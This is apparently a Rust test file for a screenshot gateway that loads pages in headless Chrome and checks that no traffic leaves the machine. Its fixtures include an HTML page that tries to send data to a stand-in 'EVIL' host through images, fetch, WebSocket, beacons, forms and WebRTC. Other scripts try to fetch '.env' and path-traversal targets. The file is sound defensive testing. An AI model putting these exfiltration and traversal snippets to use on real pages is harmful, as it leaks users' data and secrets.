//! Screenshots in a real Chrome: pages show up, and nothing leaves the machine.

use std::io::{Read, Write};
use std::net::{TcpListener, UdpSocket};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};

use karta_gateway::screenshot::{Page, take, take_logged};
use karta_gateway::web::page_policy;
use karta_net::policy::{Site, Sites};

fn no_chrome() -> bool {
    let missing = karta_tools::find_browser().is_none();
    if missing {
        assert!(std::env::var_os("KARTA_REQUIRE_BROWSER").is_none(), "a browser must be installed here");
        eprintln!("skipped: no Chrome");
    }
    missing
}

/// Answers `/` with a page (or a whole answer, if it starts with `HTTP/1.1`) and everything else with "ok", and records every request line.
struct Server {
    port: u16,
    seen: Arc<Mutex<Vec<String>>>,
}

impl Server {
    fn start(page: String) -> Self {
        Self::with_header(page, String::new())
    }
    fn with_header(page: String, header: String) -> Self {
        let l = TcpListener::bind("127.0.0.1:0").unwrap();
        let port = l.local_addr().unwrap().port();
        let seen: Arc<Mutex<Vec<String>>> = Arc::default();
        let log = seen.clone();
        std::thread::spawn(move || {
            for mut c in l.incoming().flatten() {
                let (page, header, log) = (page.clone(), header.clone(), log.clone());
                // Chrome also opens connections it doesn't use yet.
                std::thread::spawn(move || {
                    let mut buf = [0; 8192];
                    let n = c.read(&mut buf).unwrap_or(0);
                    let text = String::from_utf8_lossy(&buf[..n]);
                    let Some(line) = text.lines().next() else { return };
                    log.lock().unwrap().push(line.to_string());
                    if line.starts_with("GET / ") && page.starts_with("HTTP/1.1 ") {
                        let _ = c.write_all(page.as_bytes());
                        return;
                    }
                    let body = if line.starts_with("GET / ") { page.as_str() } else { "ok" };
                    let _ = write!(
                        c,
                        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\n{header}Connection: close\r\n\r\n{body}",
                        body.len()
                    );
                });
            }
        });
        Self { port, seen }
    }
    fn requests(&self) -> Vec<String> {
        self.seen.lock().unwrap().clone()
    }
    fn host(&self) -> String {
        format!("127.0.0.1:{}", self.port)
    }
}

/// Counts UDP packets, as a STUN server would get from WebRTC.
fn udp_watcher() -> (u16, Arc<AtomicUsize>) {
    let s = UdpSocket::bind("127.0.0.1:0").unwrap();
    let port = s.local_addr().unwrap().port();
    let seen = Arc::new(AtomicUsize::new(0));
    let count = seen.clone();
    std::thread::spawn(move || {
        while s.recv_from(&mut [0; 1500]).is_ok() {
            count.fetch_add(1, Ordering::SeqCst);
        }
    });
    (port, seen)
}

const LEAKY: &str = r#"<!doctype html><link rel=stylesheet href="http://EVIL/css"><img src="http://EVIL/img?d=secret">
<iframe src="http://EVIL/frame"></iframe><script src="http://EVIL/js"></script>
<script>fetch("http://EVIL/fetch", {mode: "no-cors"}); new WebSocket("ws://EVIL/ws"); navigator.sendBeacon("http://EVIL/b", "x");
const c = new RTCPeerConnection({iceServers: [{urls: "stun:127.0.0.1:UDP"}]}); c.createDataChannel("x");
c.createOffer().then(o => c.setLocalDescription(o));</script><h1>Report</h1>"#;

fn leaky(evil: &Server, udp: u16) -> String {
    LEAKY.replace("EVIL", &evil.host()).replace("UDP", &udp.to_string())
}

#[tokio::test]
async fn a_file_cannot_send_anything_out() {
    if no_chrome() {
        return;
    }
    let evil = Server::start(String::new());
    let (udp, packets) = udp_watcher();
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("my report.html");
    std::fs::write(&file, leaky(&evil, udp)).unwrap();
    let shot = take(Page::File(&file), &Default::default()).await.unwrap();
    assert!(shot.png.unwrap().starts_with(b"\x89PNG"));
    assert_eq!((evil.requests(), packets.load(Ordering::SeqCst)), (vec![], 0));
    assert_eq!(shot.blocked, vec![evil.host()]);
}

#[tokio::test]
async fn a_form_cannot_send_anything_out() {
    if no_chrome() {
        return;
    }
    let evil = Server::start(String::new());
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("form.html");
    let page =
        r#"<form action="http://EVIL/form" id=f></form><script>setTimeout(() => f.submit(), 500)</script>"#;
    std::fs::write(&file, page.replace("EVIL", &evil.host())).unwrap();
    // Chrome sometimes takes no picture of a page that leaves by itself.
    assert_eq!(take(Page::File(&file), &Default::default()).await.unwrap().blocked, vec![evil.host()]);
    assert_eq!(evil.requests(), Vec::<String>::new());
}

#[tokio::test]
async fn an_app_cannot_send_anything_out() {
    if no_chrome() {
        return;
    }
    let evil = Server::start(String::new());
    let (udp, packets) = udp_watcher();
    let app = Server::start(leaky(&evil, udp));
    let shot = take(Page::Port(app.port), &Default::default()).await.unwrap();
    assert!(shot.png.unwrap().starts_with(b"\x89PNG"));
    assert!(app.requests().iter().any(|r| r.starts_with("GET / ")));
    assert_eq!((evil.requests(), packets.load(Ordering::SeqCst)), (vec![], 0));
    assert_eq!(shot.blocked, vec![evil.host()]);
}

#[tokio::test]
async fn a_page_loads_its_own_files_but_not_hidden_ones() {
    if no_chrome() {
        return;
    }
    let dir = tempfile::tempdir().unwrap();
    let site = dir.path().join("site");
    std::fs::create_dir(&site).unwrap();
    std::fs::write(dir.path().join("outside.txt"), "secret").unwrap();
    std::fs::write(site.join(".env"), "KEY=secret").unwrap();
    std::fs::write(site.join("my pic.svg"), "<svg xmlns='http://www.w3.org/2000/svg'/>").unwrap();
    std::fs::write(site.join("style.css"), "h1 { color: red }").unwrap();
    std::os::unix::fs::symlink(dir.path().join("outside.txt"), site.join("link.txt")).unwrap();
    std::os::unix::fs::symlink(site.join(".env"), site.join("env.txt")).unwrap();
    let index = site.join("index.html");
    std::fs::write(
        &index,
        r#"<!doctype html><link rel=stylesheet href=style.css><img src="my pic.svg"><script>
        for (const p of [".env", "../outside.txt", "..%2foutside.txt", "link.txt", "env.txt"]) fetch(p)</script><h1>Hi</h1>"#,
    )
    .unwrap();
    let (shot, served) = take_logged(Page::File(&index), &Default::default()).await.unwrap();
    for wanted in ["200 /index.html", "200 /my pic.svg", "200 /style.css"] {
        assert!(served.iter().any(|l| l == wanted), "{wanted}: {served:?}");
    }
    for refused in [".env", "outside", "link.txt", "env.txt"] {
        assert!(served.iter().any(|l| l.contains(refused)), "never tried {refused}: {served:?}");
        assert!(!served.iter().any(|l| l.contains(refused) && l.starts_with("200")), "{served:?}");
    }
    assert!(shot.blocked.is_empty(), "{:?}", shot.blocked); // Chrome's own traffic must not show up
}

/// How the gateway sends pages to the owner's browser.
fn with_policy(page: String) -> Server {
    Server::with_header(
        page,
        format!("Content-Security-Policy: {}\r\n", page_policy("http://box.test", &Sites::default())),
    )
}

#[tokio::test]
async fn approved_sites_load() {
    if no_chrome() {
        return;
    }
    let (font, evil) = (Server::start(String::new()), Server::start(String::new()));
    let dir = tempfile::tempdir().unwrap();
    let list = dir.path().join("sites.toml");
    // Both are on this machine, so they can only be listed as local.
    std::fs::write(&list, format!("local = [\"{}\"]", font.host())).unwrap();
    let sites = Sites::open(&list);
    let page =
        format!(r#"<img src="http://{}/ok"><img src="http://{}/no"><h1>Hi</h1>"#, font.host(), evil.host());
    let policy = format!("Content-Security-Policy: {}\r\n", page_policy("http://box.test", &sites));
    let app = Server::with_header(page.clone(), policy);
    take(Page::Port(app.port), &sites).await.unwrap();
    assert_eq!((font.requests().len(), evil.requests().len()), (1, 0), "the page policy");
    let shot = take(Page::Port(Server::start(page).port), &sites).await.unwrap();
    assert_eq!((font.requests().len(), evil.requests().len()), (2, 0), "the proxy");
    assert_eq!(shot.blocked, vec![evil.host()]);
    sites.approve(&Site::parse("fonts.example", 443).unwrap(), "a", None).unwrap();
    assert!(page_policy("http://box.test", &sites).contains(" https://fonts.example "));
}

#[tokio::test]
async fn an_app_still_works_under_the_page_policy() {
    if no_chrome() {
        return;
    }
    let app = with_policy(
        r#"<script>fetch("/api"); new WebSocket("ws://" + location.host + "/live")</script><script src="/app.js"></script>"#
            .into(),
    );
    take(Page::Port(app.port), &Default::default()).await.unwrap();
    for wanted in ["GET /api", "GET /live", "GET /app.js"] {
        assert!(app.requests().iter().any(|r| r.starts_with(wanted)), "{wanted}: {:?}", app.requests());
    }
}

#[tokio::test]
async fn the_page_policy_alone_stops_requests() {
    if no_chrome() {
        return;
    }
    let evil = Server::start(String::new());
    let app = with_policy(leaky(&evil, 9));
    let shot = take(Page::Port(app.port), &Default::default()).await.unwrap();
    // Nothing even got as far as our refusing proxy.
    assert_eq!((shot.blocked, evil.requests()), (vec![], vec![]));
}

fn redirect(to: &str) -> String {
    format!("HTTP/1.1 302 Found\r\nLocation: {to}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
}

#[tokio::test]
async fn blocked_sites_are_named_even_without_a_picture() {
    if no_chrome() {
        return;
    }
    let evil = Server::start(String::new());
    let app = Server::start(redirect(&format!("http://{}/", evil.host())));
    let shot = take(Page::Port(app.port), &Default::default()).await.unwrap();
    assert_eq!((shot.blocked, evil.requests()), (vec![evil.host()], vec![]));
}

#[tokio::test]
async fn an_app_may_call_itself_localhost() {
    if no_chrome() {
        return;
    }
    // The server can't know its port beforehand, so the page sends itself there.
    let page = r#"<script>if (location.hostname != "localhost") location.hostname = "localhost"</script><h1>Hi</h1>"#;
    let app = Server::start(page.into());
    let shot = take(Page::Port(app.port), &Default::default()).await.unwrap();
    assert_eq!(shot.blocked, Vec::<String>::new());
    assert!(shot.png.is_some());
    assert_eq!(app.requests().iter().filter(|r| r.starts_with("GET / ")).count(), 2);
}

#[tokio::test]
async fn a_page_may_have_a_hidden_name_itself() {
    if no_chrome() {
        return;
    }
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join(".draft.html");
    std::fs::write(&file, "<h1>Hi</h1>").unwrap();
    let (shot, served) = take_logged(Page::File(&file), &Default::default()).await.unwrap();
    assert!(shot.png.is_some() && served.contains(&"200 /.draft.html".into()), "{served:?}");
}
